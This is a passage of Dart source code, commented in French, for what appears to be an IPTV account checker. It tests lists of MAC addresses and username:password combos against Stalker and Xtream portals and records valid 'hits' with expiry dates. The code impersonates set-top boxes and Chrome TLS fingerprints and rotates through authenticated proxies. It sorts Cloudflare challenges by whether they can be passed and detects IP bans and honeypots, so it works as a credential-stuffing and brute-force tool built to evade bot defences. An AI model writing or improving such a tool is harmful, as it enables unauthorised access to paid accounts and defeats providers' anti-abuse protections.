        if (forceIpVersion == 6) '-6',
        // TLS impersonation — curl Windows 8.0+ supporte --tls13-ciphers et --ciphers
        '--tls13-ciphers', 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256',
        '--ciphers', chromeCiphers,
        '--http1.1',    // Force HTTP/1.1 — un vrai STB MAG ne fait pas HTTP/2
        '--tls-max', '1.3', // Autorise TLS 1.3 (par défaut Chrome)
        '-w', r'\n__HTTP_CODE__:%{http_code}',
        for (final e in enriched.entries) ...['-H', '${e.key}: ${e.value}'],
        // Convertit host:port:user:pass → http://user:pass@host:port, sinon
        // curl rejette les proxies avec auth → no_response.
        if (_proxyUrlForCurl(proxy?['http']) != null) ...['--proxy', _proxyUrlForCurl(proxy!['http'])!],
        url,
      ];
      final result = await Process.run('curl', args, runInShell: false)
          .timeout(Duration(seconds: t + 4));
      if (result.exitCode != 0 && result.exitCode != 60) {
        // 60 = SSL error, mais on a -k donc ça ne devrait pas arriver
        _curlExeAvailable = result.exitCode != 127; // 127 = not found
        if (result.exitCode == 127) return (null, null);
      }
      _curlExeAvailable = true;
      final out = (result.stdout as String);
      final sepIdx = out.lastIndexOf('\n__HTTP_CODE__:');
      if (sepIdx < 0) {
        DebugLogger.log(url: url, headers: enriched, proxy: proxy?['http'],
            statusCode: null, responseBody: null);
        return (null, null);
      }
      // '\n__HTTP_CODE__:' = 15 chars → +15 pour sauter sur les chiffres du code
      final statusCode = int.tryParse(out.substring(sepIdx + 15).trim()) ?? 0;
      final body = out.substring(0, sepIdx);
      _noteSlow(false);
      DebugLogger.log(url: url, headers: enriched, proxy: proxy?['http'],
          statusCode: statusCode > 0 ? statusCode : null, responseBody: body);
      return (body.isEmpty ? null : body, statusCode > 0 ? statusCode : null);
    } catch (e) {
      _noteSlow(true);
      // ProcessException = curl introuvable → activer le fallback Dio pour les prochains appels
      if (e is ProcessException) _curlExeAvailable = false;
      return (null, null);
    }
  }

  /// Fallback HTTP via Dio (SSL ignoré) — dernier recours si curl.exe absent.
  Future<(String?, int?)> _getWithHttp(String url, Map<String, String> headers,
      {int baseTimeout = 10}) async {
    try {
      final t = Duration(seconds: _adaptiveTimeout(baseTimeout));
      final dio = Dio(BaseOptions(
        connectTimeout: t,
        receiveTimeout: t,
        validateStatus: (_) => true,
        followRedirects: true,
      ));
      (dio.httpClientAdapter as IOHttpClientAdapter).createHttpClient = () {
        final client = HttpClient()..badCertificateCallback = (_, __, ___) => true;
        return client;
      };
      dio.options.headers.addAll(headers);
      final response = await dio.get(url);
      _noteSlow(false);
      final body = response.data is String
          ? response.data as String
          : response.data?.toString();
      DebugLogger.log(url: url, headers: headers,
          statusCode: response.statusCode, responseBody: body);
      return (body, response.statusCode);
    } catch (e) {
      _noteSlow(true);
      DebugLogger.log(url: url, headers: headers,
          statusCode: null, responseBody: '(exception: $e)');
      return (null, null);
    }
  }

  /// Extrait un token depuis un bloc de headers HTTP bruts (Set-Cookie).
  /// Regex identique à V5.2.6 Red Bleu : PHPSESSID|JSESSIONID|session_id|sid|token.
  String? _extractTokenFromHeaders(String rawHeaders) {
    final m = RegExp(
      r'(?:PHPSESSID|JSESSIONID|session_id|sid|token)=([a-zA-Z0-9]{16,64})',
      caseSensitive: false,
    ).firstMatch(rawHeaders);
    return m?.group(1);
  }

  /// Détecte les faux handshakes "debug dump PHP" où le serveur retourne
  /// print_r($_SERVER) au lieu du vrai JSON Stalker.
  /// Cas typique : honeypot ou serveur en maintenance qui dump ses variables
  /// REMOTE_ADDR/HTTP_HOST/REQUEST_URI... avec un code 200 trompeur.
  /// Observé sur 2.900900.me : /c/portal.php retourne du debug, seul
  /// /portal.php renvoie un vrai {"js":{"token":"..."}}.
  bool _isDebugDumpResponse(String body) {
    if (body.isEmpty) return false;
    // Un vrai handshake Stalker commence quasi-toujours par {"js" ou {"token"
    // et contient du JSON. Un debug dump commence par REMOTE_ADDR / HTTP_HOST /
    // REQUEST_URI / REQUEST_METHOD au début de ligne (format print_r).
    final trimmed = body.trimLeft();
    if (trimmed.startsWith('{') || trimmed.startsWith('[')) return false;
    // Signatures fortes d'un debug dump PHP
    final markers = [
      'REMOTE_ADDR =',
      'REMOTE_PORT =',
      'REQUEST_METHOD =',
      'REQUEST_URI =',
      'REQUEST_TIME =',
      'HTTP_HOST =',
      'HTTP_USER-AGENT =',
    ];
    int hits = 0;
    for (final m in markers) {
      if (body.contains(m)) hits++;
      if (hits >= 2) return true; // 2 marqueurs confirmés = debug dump
    }
    return false;
  }

  /// Détecte un HTTP 200 qui n'est PAS un vrai handshake Stalker : page HTML,
  /// challenge Cloudflare servi en 200, interstitiel du proxy, etc. Un vrai
  /// handshake renvoie du JSON ({"js":... ou {"token":...). Si le corps commence
  /// par du HTML (<) ou contient des marqueurs Cloudflare/challenge, c'est un
  /// défi qu'il faut tenter de passer en UA navigateur (phase CF/Safari).
  bool _isChallenge200(String? body) {
    if (body == null || body.isEmpty) return false;
    final trimmed = body.trimLeft();
    // Vrai JSON Stalker → pas un challenge.
    if (trimmed.startsWith('{') || trimmed.startsWith('[')) return false;
    final low = body.toLowerCase();
    // HTML ou marqueurs connus de front/anti-bot.
    if (trimmed.startsWith('<') ||
        low.contains('<!doctype') ||
        low.contains('<html') ||
        low.contains('cloudflare') ||
        low.contains('cf-chl') ||
        low.contains('cf-mitigated') ||
        low.contains('just a moment') ||
        low.contains('checking your browser') ||
        low.contains('attention required') ||
        low.contains('challenge-platform')) {
      return true;
    }
    return false;
  }

  /// Classe un challenge 200 pour savoir s'il est franchissable :
  /// - 'js'      = défi JavaScript Cloudflare ("Just a moment", cf-chl) :
  ///              NON franchissable sans exécuter du JS (libcurl ne peut pas).
  /// - 'managed' = challenge managé / bot-fight (cf-mitigated, attention required) :
  ///              parfois passable avec une bonne IP + en-têtes navigateur.
  /// - 'html'    = simple page HTML (filtre UA léger) : souvent passable.
  String _challengeLabel(String? body) {
    if (body == null) return 'html';
    final low = body.toLowerCase();
    if (low.contains('just a moment') ||
        low.contains('cf-chl') ||
        low.contains('challenge-platform') ||
        low.contains('checking your browser')) {
      return 'js';
    }
    if (low.contains('cf-mitigated') ||
        low.contains('attention required') ||
        low.contains('cloudflare')) {
      return 'managed';
    }
    return 'html';
  }

  /// Détecte une page d'ERREUR CLOUDFLARE côté origine/DNS (pas un défi bot) :
  /// 1000 "DNS points to prohibited IP", 1001 DNS resolution error, 1016 origin
  /// DNS error, 1020 access denied (règle), 52x origine injoignable. Ces erreurs
  /// ne sont PAS franchissables (ni UA, ni proxy) : le front refuse de router
  /// vers l'origine. Retourne le code CF (ex "1000") ou '' si ce n'est pas ça.
  String _cfOriginErrorCode(String? body) {
    if (body == null || body.isEmpty) return '';
    final low = body.toLowerCase();
    if (!low.contains('cloudflare')) return '';
    // Code explicite dans la page d'erreur CF (errorCode: NNNN / "error code NNNN").
    final m = RegExp(r'error\s*code[:\s]*?(\d{3,4})', caseSensitive: false).firstMatch(low) ??
              RegExp(r'errorcode["\s:]*?(\d{3,4})', caseSensitive: false).firstMatch(low);
    if (m != null) {
      final code = m.group(1)!;
      const originErrors = {'1000', '1001', '1002', '1016', '1018', '1020', '520', '521', '522', '523', '524', '525', '526'};
      if (originErrors.contains(code)) return code;
    }
    // Repli sur les titres connus si le code n'est pas lisible.
    if (low.contains('dns points to prohibited ip')) return '1000';
    if (low.contains('dns resolution error')) return '1001';
    if (low.contains('origin dns error')) return '1016';
    if (low.contains('web server is down')) return '521';
    if (low.contains('connection timed out')) return '522';
    if (low.contains('origin is unreachable')) return '523';
    return '';
  }

  /// Extrait le token depuis le body d'un handshake Stalker, en rejetant
  /// explicitement les réponses "debug dump" qui simulent un 200 OK sans
  /// retourner de vrai JSON. Utilise la regex "token":"..." classique.
  String? _extractTokenFromBody(String body) {
    if (_isDebugDumpResponse(body)) return null;
    final m = RegExp(r'"token"\s*:\s*"([^"]+)"').firstMatch(body);
    return m?.group(1);
  }

  /// Extrait la valeur du header Retry-After (en secondes).
  /// V5.2.6 respecte ce header avec un cap à 15 s.
  int? _extractRetryAfter(String rawHeaders) {
    final m = RegExp(r'Retry-After:\s*(\d+)', caseSensitive: false).firstMatch(rawHeaders);
    if (m != null) return int.tryParse(m.group(1)!);
    return null;
  }

  /// GET handshake avec capture des headers de réponse pour extraire le token
  /// depuis Set-Cookie (certains portails ne le mettent que là, pas dans le JSON).
  /// Retourne (body, statusCode, cookieToken, retryAfterSec).
  Future<(String?, int?, String?, int?)> _handshakeGet(
      String url, Map<String, String> headers,
      {Map<String, String>? proxy}) async {
    if (!_curlSupported) {
      // curl.exe avec -i pour capturer les headers de réponse
      if (_curlExeAvailable != false) {
        try {
          final t = _adaptiveTimeout(10);
          final args = <String>[
            '-s', '-k', '-i', '--compressed',
            '--max-time', '$t',
            '--connect-timeout', '${(t / 2).ceil()}',
            if (forceIpVersion == 4) '-4',
            if (forceIpVersion == 6) '-6',
            '-w', r'\n__HTTP_CODE__:%{http_code}',
            for (final e in headers.entries) ...['-H', '${e.key}: ${e.value}'],
            // Convertit host:port:user:pass → http://user:pass@host:port, sinon
            // curl rejette les proxies avec auth → no_response (bug sru.ac.th).
            if (_proxyUrlForCurl(proxy?['http']) != null) ...['--proxy', _proxyUrlForCurl(proxy!['http'])!],
            url,
          ];
          final result = await Process.run('curl', args, runInShell: false)
              .timeout(Duration(seconds: t + 4));
          if (result.exitCode == 127) {
            _curlExeAvailable = false;
          } else {
            _curlExeAvailable = true;
            final out = result.stdout as String;
            final sepIdx = out.lastIndexOf('\n__HTTP_CODE__:');
            if (sepIdx >= 0) {
              final sc = int.tryParse(out.substring(sepIdx + 15).trim()) ?? 0;
              final fullContent = out.substring(0, sepIdx);
              // Séparer headers/body sur la première ligne vide (CRLF ou LF)
              final hSep = fullContent.indexOf('\r\n\r\n');
              final hSep2 = fullContent.indexOf('\n\n');
              String rawH = '';
              String body = fullContent;
              if (hSep >= 0) {
                rawH = fullContent.substring(0, hSep);
                body = fullContent.substring(hSep + 4);
              } else if (hSep2 >= 0) {
                rawH = fullContent.substring(0, hSep2);
                body = fullContent.substring(hSep2 + 2);
              }
              final cookieToken = rawH.isNotEmpty ? _extractTokenFromHeaders(rawH) : null;
              final retryAfterSec = rawH.isNotEmpty ? _extractRetryAfter(rawH) : null;
              DebugLogger.log(url: url, headers: headers, proxy: proxy?['http'],
                  statusCode: sc > 0 ? sc : null, responseBody: fullContent);
              return (body.isEmpty ? null : body, sc > 0 ? sc : null, cookieToken, retryAfterSec);
            }
            DebugLogger.log(url: url, headers: headers, proxy: proxy?['http'],
                statusCode: null, responseBody: out.isEmpty ? null : out);
            return (null, null, null, null);
          }
        } catch (e) {
          if (e is ProcessException) _curlExeAvailable = false;
        }
      }
      // Fallback Dio (sans capture headers)
      final r = await _getWithHttp(url, headers, baseTimeout: 10);
      return (r.$1, r.$2, null, null);
    }
    // flutter_curl path (Android/iOS)
    try {
      final client = await _getCurl();
      final t = Duration(seconds: _adaptiveTimeout(10));
      final proxyStr = _proxyUrlForCurl(proxy?['http']);
      final res = await client.send(Request(
        method: 'GET', url: url, headers: headers,
        timeout: t, connectTimeout: t, proxy: proxyStr,
      )).timeout(t + const Duration(seconds: 2));
      String? cookieToken;
      int? retryAfterSec;
      try {
        final setCookieRaw = res.headers.entries
            .where((e) => e.key.toLowerCase() == 'set-cookie')
            .map((e) => e.value)
            .join('; ');
        if (setCookieRaw.isNotEmpty) cookieToken = _extractTokenFromHeaders(setCookieRaw);
        final raHeader = res.headers.entries
            .where((e) => e.key.toLowerCase() == 'retry-after')
            .map((e) => e.value)
            .firstOrNull;
        if (raHeader != null) retryAfterSec = int.tryParse(raHeader.trim());
      } catch (_) {}
      DebugLogger.log(url: url, headers: headers, proxy: proxy?['http'],
          statusCode: res.statusCode, responseBody: res.text());
      return (res.text(), res.statusCode, cookieToken, retryAfterSec);
    } catch (e) {
      DebugLogger.log(url: url, headers: headers, proxy: proxy?['http'],
          statusCode: null, responseBody: '(exception: $e)');
      return (null, null, null, null);
    }
  }

  /// GET pour le Handshake MAG via flutter_curl (empreinte TLS libcurl).
  /// Sur Desktop : utilise curl.exe (même fingerprint libcurl) ; si absent → Dio.
  Future<(String?, int?)> _getWithCurl(String url, Map<String, String> headers,
      {int baseTimeout = 10, Map<String, String>? proxy}) async {
    if (!_curlSupported) {
      // curl.exe disponible (ou pas encore testé) : on tente
      if (_curlExeAvailable != false) {
        final res = await _getWithCurlExe(url, headers, baseTimeout: baseTimeout, proxy: proxy);
        if (_curlExeAvailable == true) return res;
      }
      // curl.exe absent : fallback Dio
      return _getWithHttp(url, headers, baseTimeout: baseTimeout);
    }
    try {
      final client = await _getCurl();
      final t = Duration(seconds: _adaptiveTimeout(baseTimeout));

      // Gere host:port, host:port:user:pass et user:pass@host:port.
      final proxyStr = _proxyUrlForCurl(proxy?['http']);

      // Timeout Dart DUR : flutter_curl n'applique pas toujours son timeout
      // interne (certains serveurs laissent la connexion ouverte), donc on
      // coupe nous-memes au-dela de la limite pour ne jamais rester bloque.
      final res = await client.send(Request(
        method: 'GET',
        url: url,
        headers: headers,
        timeout: t,
        connectTimeout: t,
        proxy: proxyStr,
      )).timeout(t + const Duration(seconds: 2));
      _noteSlow(false);
      return (res.text(), res.statusCode);
    } catch (_) {
      _noteSlow(true);
      return (null, null);
    }
  }

  /// Un combo au format MAC (xx:xx:xx:xx:xx:xx) → c'est forcément du MAG.
  bool _looksLikeMac(String combo) {
    final m = Uri.decodeComponent(combo.trim()).toUpperCase().replaceAll('-', ':');
    return RegExp(r'^([0-9A-F]{2}:){5}[0-9A-F]{2}$').hasMatch(m);
  }

  /// Re-tente d'extraire la date d'expiration pour un hit MAG qui a renvoyé "Inconnu".
  /// [hostEndpoint] = URL complète du portail (ex: http://srv:8080/c/portal.php)
  /// [mac] = adresse MAC (xx:xx:xx:xx:xx:xx)
  /// [token] = token de session du hit (peut être vide)
  /// Retourne la date formatée (DD/MM/YYYY) ou null si toujours inconnue.
  Future<String?> recheckExpiry(String hostEndpoint, String mac, String token, Map<String, String>? proxy) async {
    final macDecode = mac.toUpperCase().replaceAll('-', ':');
    final ids = _generateIds(macDecode);
    try {
      final uri = Uri.parse(hostEndpoint);
      final port = uri.port;
      final serv = uri.host + (port != 80 && port != 443 && port != 0 ? ':$port' : '');
      final ua = _randomUa(_magUserAgents);
      final headers = _getMagHeaders(hostEndpoint, serv, ua, macDecode, ids['adid']!, token);
      return await _deepExtractExpiration(hostEndpoint, headers, proxy, token: token);
    } catch (_) {
      return null;
    }
  }

  /// Inverse le schéma d'une URL : http↔https.
  String _flipScheme(String url) {
    if (url.startsWith('https://')) return url.replaceFirst('https://', 'http://');
    if (url.startsWith('http://')) return url.replaceFirst('http://', 'https://');
    return url;
  }

  // Recherche la dernière occurrence de [needle] dans [hay] (octets).
  int _lastIndexOfBytes(List<int> hay, List<int> needle) {
    for (int i = hay.length - needle.length; i >= 0; i--) {
      bool ok = true;
      for (int j = 0; j < needle.length; j++) {
        if (hay[i + j] != needle[j]) { ok = false; break; }
      }
      if (ok) return i;
    }
    return -1;
  }

  int _indexOfBytes(List<int> hay, List<int> needle) {
    for (int i = 0; i <= hay.length - needle.length; i++) {
      bool ok = true;
      for (int j = 0; j < needle.length; j++) {
        if (hay[i + j] != needle[j]) { ok = false; break; }
      }
      if (ok) return i;
    }
    return -1;
  }

  Future<(String?, int?)> _runCurlImpersonate(String batPath, String url,
      Map<String, String> headers, {Map<String, String>? proxy, int timeoutSec = 10}) async {
    // Convertit le format proxy (host:port, host:port:user:pass ou
    // user:pass@host:port) en URL curl valide. SANS ça, curl rejette les proxies
    // avec auth (4 parties) → no_response sur tous les MAC (bug uhq.monster).
    final proxyUrl = _proxyUrlForCurl(proxy?['http']);
    // -i inclut les headers (détection Server: cloudflare / CF-RAY).
    // -w écrit le code HTTP à la fin (syntaxe simple %{http_code} : %header{}
    // n'est pas supporté par ce curl-impersonate et cassait la sortie).
    // On capture en OCTETS et on décompresse le gzip nous-mêmes en Dart : le
    // --compressed du preset ne décompresse pas toujours (zstd/br), ce qui
    // laissait le body JSON binaire → expiration illisible.
    final args = <String>[
      '-s', '-i', '-w', r'\n__HTTP_CODE__:%{http_code}',
      '--max-time', '$timeoutSec',
      for (final e in headers.entries) ...['-H', '${e.key}: ${e.value}'],
      if (proxyUrl != null) ...['-x', proxyUrl],
      url,
    ];
    try {
      final r = await Process.run(batPath, args, runInShell: true, stdoutEncoding: null)
          .timeout(Duration(seconds: timeoutSec + 4));
      final bytes = (r.stdout as List<int>);
      final marker = utf8.encode('\n__HTTP_CODE__:');
      final idx = _lastIndexOfBytes(bytes, marker);
      if (idx < 0) {
        DebugLogger.log(url: url, headers: headers, proxy: proxy?['http'],
            statusCode: null, responseBody: null);
        return (null, null);
      }
      final code = int.tryParse(
          utf8.decode(bytes.sublist(idx + marker.length), allowMalformed: true).trim()) ?? 0;
      final responseBytes = bytes.sublist(0, idx);
      // Séparer headers HTTP (texte) et body (peut être gzip)
      final sep = _indexOfBytes(responseBytes, utf8.encode('\r\n\r\n'));
      String headersStr = '';
      List<int> bodyBytes = responseBytes;
      if (sep >= 0) {
        headersStr = utf8.decode(responseBytes.sublist(0, sep), allowMalformed: true);
        bodyBytes = responseBytes.sublist(sep + 4);
      }
      // Décompresser le body si gzip (magic 1F 8B)
      String bodyStr;
      if (bodyBytes.length >= 2 && bodyBytes[0] == 0x1f && bodyBytes[1] == 0x8b) {
        try {
          bodyStr = utf8.decode(gzip.decode(bodyBytes), allowMalformed: true);
        } catch (_) {
          bodyStr = utf8.decode(bodyBytes, allowMalformed: true);
        }
      } else {
        bodyStr = utf8.decode(bodyBytes, allowMalformed: true);
      }
      final full = '$headersStr\n$bodyStr';
      DebugLogger.log(url: url, headers: headers, proxy: proxy?['http'],
          statusCode: code > 0 ? code : null, responseBody: full);
      return (full.isEmpty ? null : full, code > 0 ? code : null);
    } catch (e) {
      DebugLogger.log(url: url, headers: headers, proxy: proxy?['http'],
          statusCode: null, responseBody: '(exception: $e)');
      return (null, null);
    }
  }

  /// Mode Pure (à la OvAin) : hit = juste un call direct account_info avec
  /// Authorization Bearer sur le portail. Ni handshake, ni get_profile. Utilisé
  /// quand l'utilisateur a déjà un token valide (réseau connu, portail premium).
  /// Retourne {'valid', 'responseCode', 'reason', 'exp'(si parsable)}.
  Future<Map<String, dynamic>> pureCheckAccount(String server, String mac, String bearer,
      {Map<String, String>? proxy, int timeoutSec = 10}) async {
    final macC = mac.trim().toUpperCase().replaceAll('-', ':');
    if (!_isValidStalkerMac(macC)) {
      return {'valid': false, 'reason': 'MAC non-Stalker', 'responseCode': 'FAIL'};
    }
    final cleaned = server.trim().replaceAll(RegExp(r'/+$'), '');
    // Si l'utilisateur a mis un endpoint explicite, on le respecte. Sinon on
    // essaie plusieurs chemins jusqu'à en trouver un qui ne renvoie pas 404
    // (certains portails utilisent /portal.php, d'autres /c/portal.php, etc.).
    final List<String> endpoints;
    if (cleaned.endsWith('/c/portal.php') || cleaned.endsWith('/portal.php') ||
        cleaned.endsWith('/server/load.php') || cleaned.endsWith('/load.php')) {
      endpoints = [cleaned];
    } else {
      endpoints = [
        '$cleaned/c/portal.php',
        '$cleaned/portal.php',
        '$cleaned/stalker_portal/server/load.php',
        '$cleaned/server/load.php',
      ];
    }
    final headers = <String, String>{
      'Authorization': 'Bearer $bearer',
      'Cookie': 'mac=$macC; stb_lang=en; timezone=Europe/Paris; debug=1; adid=',
      'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      'Connection': 'keep-alive',
    };

    Map<String, dynamic> last = {'valid': false, 'responseCode': 'FAIL', 'reason': 'no_endpoint'};
    for (final portal in endpoints) {
      final url = '$portal?type=account_info&action=get_main_info&JsHttpRequest=1-xml';
      try {
        (String?, int?) response;
        final cimpBat = CurlImpersonate.chrome124Path;
        if (cimpBat != null) {
          response = await _runCurlImpersonate(cimpBat, url, headers, proxy: proxy, timeoutSec: timeoutSec);
        } else {
          response = await _getWithCurl(url, headers, proxy: proxy)
              .timeout(Duration(seconds: timeoutSec), onTimeout: () => (null, null));
        }
        final body = response.$1;
        final status = response.$2;
        final code = status ?? 0;
        final bodyLow = (body ?? '').toLowerCase();

        if (bodyLow.contains('access denied') ||
            bodyLow.contains('attention required') ||
            (bodyLow.contains('blocked') && !bodyLow.contains('cf-ray'))) {
          return {'valid': false, 'responseCode': 'BAN', 'reason': 'blocked', 'httpStatus': code};
        }
        if (code == 403 || code == 429 || code == 503 || code == 520 || code == 521 || code == 430) {
          return {'valid': false, 'responseCode': 'BAN_IP', 'reason': 'ban $code', 'httpStatus': code};
        }
        if (code == 404) {
          // Mauvais endpoint pour ce serveur → on tente le suivant.
          last = {'valid': false, 'responseCode': 'INVALID', 'reason': 'endpoint 404 ($portal)', 'httpStatus': 404};
          continue;
        }
        // Détection HIT : un vrai compte renvoie du JSON Stalker {"js":{...}}.
        // On NE se fie PLUS à la seule présence de Cloudflare (cf-ray /
        // server: cloudflare) : un 404 ou un honeypot passe aussi par CF, ce
        // qui créait des faux hits. Critère = le body contient vraiment "js"
        // (ou un JSON ouvrant en l'absence de proxy, cas réseau direct).
        if (code == 200 && body != null) {
          // Isole la partie body (après les headers HTTP) pour ne pas matcher
          // "js" dans un header par hasard.
          final sepIdx = body.indexOf('\r\n\r\n');
          final bodyOnly = sepIdx >= 0 ? body.substring(sepIdx + 4) : body;
          final hasJs = bodyOnly.contains('"js"');
          final looksJson = bodyOnly.trimLeft().startsWith('{');
          final isHit = hasJs || (proxy == null && looksJson);
          if (isHit) {
            // Extraction robuste de l'expiration : on isole le JSON du body
            // (le body contient headers HTTP + corps car -i), puis on utilise
            // _extractExpiryFromJs (20+ champs : end_date, exp_date, phone=ts,
            // tariff_expired_date… + sous-objets data/account/user/info).
            String? exp;
            try {
              final jsonStart = bodyOnly.indexOf('{');
              if (jsonStart >= 0) {
                final jsonStr = bodyOnly.substring(jsonStart);
                final data = jsonDecode(jsonStr);
                if (data is Map) {
                  final js = data['js'] ?? data;
                  exp = _extractExpiryFromJs(js);
                }
              }
            } catch (_) {}
            // Fallback regex si le JSON n'a pas pu être parsé
            if (exp == null || exp.isEmpty) {
              final expMatch = RegExp(r'"(?:phone|end_date|expire|expiration|exp_date|tariff_expired_date)"\s*:\s*"?([^",}]+)"?').firstMatch(bodyOnly);
              if (expMatch != null) {
                final raw = expMatch.group(1)?.trim() ?? '';
                if (raw.isNotEmpty && !_nullDates.contains(raw)) exp = _normalizeExpiry(raw);
              }
            }
            return {
              'valid': true, 'responseCode': '200', 'reason': 'account_info OK',
              'type': 'mag', 'mac': macC, 'host': portal,
              'exp': (exp != null && exp.isNotEmpty) ? exp : 'inconnue',
              'live_total': 0, 'vod_total': 0, 'series_total': 0,
            };
          }
        }
        // Réponse exploitable mais pas un hit → on garde et on ne tente pas
        // d'autres endpoints (ce chemin répond, inutile d'en chercher un autre).
        return {'valid': false, 'responseCode': code.toString(), 'reason': 'no_js', 'httpStatus': code};
      } catch (e) {
        last = {'valid': false, 'responseCode': 'ERR', 'reason': e.toString().substring(0, 40 > e.toString().length ? e.toString().length : 40)};
      }
    }
    return last;
  }

  Future<Map<String, dynamic>> checkAccount(String server, String combo, String type, Map<String, String>? proxy, {String? portalEndpoint, String? forcedUaName}) async {
    final c = combo.trim();

    // Détection automatique FIABLE basée sur le format du combo :
    // un MAC → MAG, sinon user:pass → Xtream (repli M3U en mode universal).
    String effectiveType = type;
    if (type == 'auto' || type == 'universal') {
      effectiveType = _looksLikeMac(c) ? 'mag' : 'xtream';
    }

    // ── TCP pre-check : éliminer les serveurs morts en <3s ──────────────────
    // Pas de pre-check pour MAG (les endpoints candidats varient et le
    // handshake lui-même sert de test) ni quand on passe par un proxy
    // (le TCP irait directement au serveur, pas via le proxy).
    if (effectiveType != 'mag' && proxy == null) {
      var srvUrl = server.trim();
      if (!srvUrl.startsWith('http')) srvUrl = 'http://$srvUrl';
      final (host, port) = _hostPortFromUrl(srvUrl);
      if (host.isNotEmpty) {
        final alive = await _tcpPreCheck(host, port);
        if (!alive) {
          // Essayer le port HTTPS si on était en HTTP et inversement
          final altPort = port == 80 ? 443 : (port == 443 ? 80 : 0);
          if (altPort > 0) {
            final alive2 = await _tcpPreCheck(host, altPort);
            if (alive2) {
              // Basculer le schéma pour le reste du scan
              server = _flipScheme(srvUrl);
            } else {
              return {'valid': false, 'responseCode': 'TCP', 'reason': 'Serveur injoignable (TCP pre-check)'};
            }
          } else {
            return {'valid': false, 'responseCode': 'TCP', 'reason': 'Serveur injoignable (TCP pre-check)'};
          }
        }
      }
    }

    if (effectiveType == 'mag') {
      return await _checkMac(server, c, proxy, portalEndpoint: portalEndpoint, forcedUaName: forcedUaName);
    }

    // ── Parseur multi-format de combo Xtream (façon Red_Bleu) ──────────────
    // Formats supportés (en plus de user:pass classique) :
    //   server|user:pass         → serveur dans le combo
    //   user:pass@server:port    → serveur après le @
    //   server:port:user:pass    → 4 segments, 2ème = port numérique
    String effectiveServer = server;
    String workingCombo = c;

    if (!_looksLikeMac(c)) {
      if (c.contains('|')) {
        final pipeIdx = c.indexOf('|');
        final embeddedServer = c.substring(0, pipeIdx).trim();
        final rest = c.substring(pipeIdx + 1).trim();
        if (embeddedServer.isNotEmpty && rest.contains(':')) {
          effectiveServer = embeddedServer;
          workingCombo = rest;
        }
      } else if (c.contains('@')) {
        final atIdx = c.lastIndexOf('@');
        final userpass = c.substring(0, atIdx).trim();
        final embeddedServer = c.substring(atIdx + 1).trim();
        if (embeddedServer.isNotEmpty && userpass.contains(':')) {
          effectiveServer = embeddedServer;
          workingCombo = userpass;
        }
      } else {
        final p = c.split(':');
        if (p.length >= 4) {
          final maybePort = int.tryParse(p[1]);
          if (maybePort != null && maybePort > 0 && maybePort < 65536) {
            effectiveServer = '${p[0]}:${p[1]}';
            workingCombo = p.sublist(2).join(':');
          }
        }
      }
    }

    final parts = workingCombo.split(':');
    if (parts.length < 2) return {'valid': false, 'responseCode': 'Format invalide'};
    final user = parts[0];
    final pass = parts.sublist(1).join(':');

    if (effectiveType == 'm3u') {
      return await _checkM3U(effectiveServer, user, pass, proxy);
    }

    // ── Xtream : essai principal + fallback HTTP↔HTTPS ──────────────────────
    final xt = await _checkXtream(effectiveServer, user, pass, proxy);
    if (xt['valid'] != true && xt['responseCode'] == 'FAIL') {
      // Connexion échouée → retenter avec le schéma inversé
      final altServer = _flipScheme(effectiveServer.startsWith('http') ? effectiveServer : 'http://$effectiveServer');
      if (altServer != effectiveServer && altServer != 'http://$effectiveServer') {
        final xt2 = await _checkXtream(altServer, user, pass, proxy);
        if (xt2['valid'] == true) return xt2;
      }
    }
    // En mode universal : si Xtream échoue, on tente le M3U en secours.
    if (type == 'universal' && xt['valid'] != true) {
      final m3u = await _checkM3U(effectiveServer, user, pass, proxy);
      if (m3u['valid'] == true) return m3u;
    }
    return xt;
  }

  /// Nettoie l'URL saisie : ajoute le schema, corrige la faute de frappe
  /// courante "portal php" (espace a la place du point) et supprime les
  /// espaces parasites qui genereraient des chemins "portal%20php" inutiles.
  String _sanitizeServer(String rawServer) {
    var raw = rawServer.trim();
    if (!raw.startsWith('http://') && !raw.startsWith('https://')) {
      raw = 'http://$raw';
    }
    raw = raw.replaceAll('%20', ' ');
    // "portal php" / "load php" -> "portal.php" / "load.php"
    raw = raw.replaceAll(RegExp(r'\s+php\b', caseSensitive: false), '.php');
    // Tout espace restant dans l'URL est une faute de frappe : on l'enleve.
    raw = raw.replaceAll(RegExp(r'\s+'), '');
    return raw;
  }

  Map<String, String> _normalizeMagPortal(String rawServer) {
    var raw = _sanitizeServer(rawServer);
    final parsed = Uri.parse(raw);
    final scheme = parsed.scheme.isEmpty ? 'http' : parsed.scheme;
    final isDefaultPort = (scheme == 'http' && parsed.port == 80) || (scheme == 'https' && parsed.port == 443);
    final netloc = (parsed.hasPort && !isDefaultPort) ? '${parsed.host}:${parsed.port}' : parsed.host;
    final portalBase = '$scheme://$netloc';

    final path = parsed.path;
    String hostEndpoint;
    if (path.isEmpty || path == '/') {
      hostEndpoint = '$portalBase/c/portal.php';
    } else if (path.endsWith('.php')) {
      hostEndpoint = '$portalBase$path';
    } else {
      hostEndpoint = '$portalBase${path.replaceAll(RegExp(r'/+$'), '')}/portal.php';
    }

    return {'hostEndpoint': hostEndpoint, 'portalBase': portalBase, 'serv': netloc};
  }

  /// Liste ordonnée de chemins de portail à tester pour le handshake.
  /// Beaucoup de panels servent le portail ailleurs que /c/portal.php
  /// (par ex. /portal.php ou /server/load.php). On essaie les variantes
  /// courantes jusqu'a obtenir un token.
  List<String> _magEndpointCandidates(String rawServer) {
    final portal = _normalizeMagPortal(rawServer);
    final primary = portal['hostEndpoint']!;
    final base = portal['portalBase']!;

    // Chemin de base fourni par l'utilisateur, sans le fichier .php ni les /
    final raw = _sanitizeServer(rawServer);
    final parsed = Uri.parse(raw);
    var cleanPath = parsed.path.replaceAll(RegExp(r'/+$'), '');
    if (cleanPath.endsWith('.php')) {
      final slash = cleanPath.lastIndexOf('/');
      cleanPath = slash > 0 ? cleanPath.substring(0, slash) : '';
    }

    final candidates = <String>[
      primary,
      if (cleanPath.isNotEmpty) '$base$cleanPath/portal.php',
      '$base/portal.php',     // Figaro, honeypots : /c/ fait 404
      '$base/c/portal.php',   // Stalker classique
      if (cleanPath.isNotEmpty) '$base$cleanPath/server/load.php',
      '$base/c/server/load.php',
      '$base/server/load.php',
      '$base/stalker_portal/server/load.php',
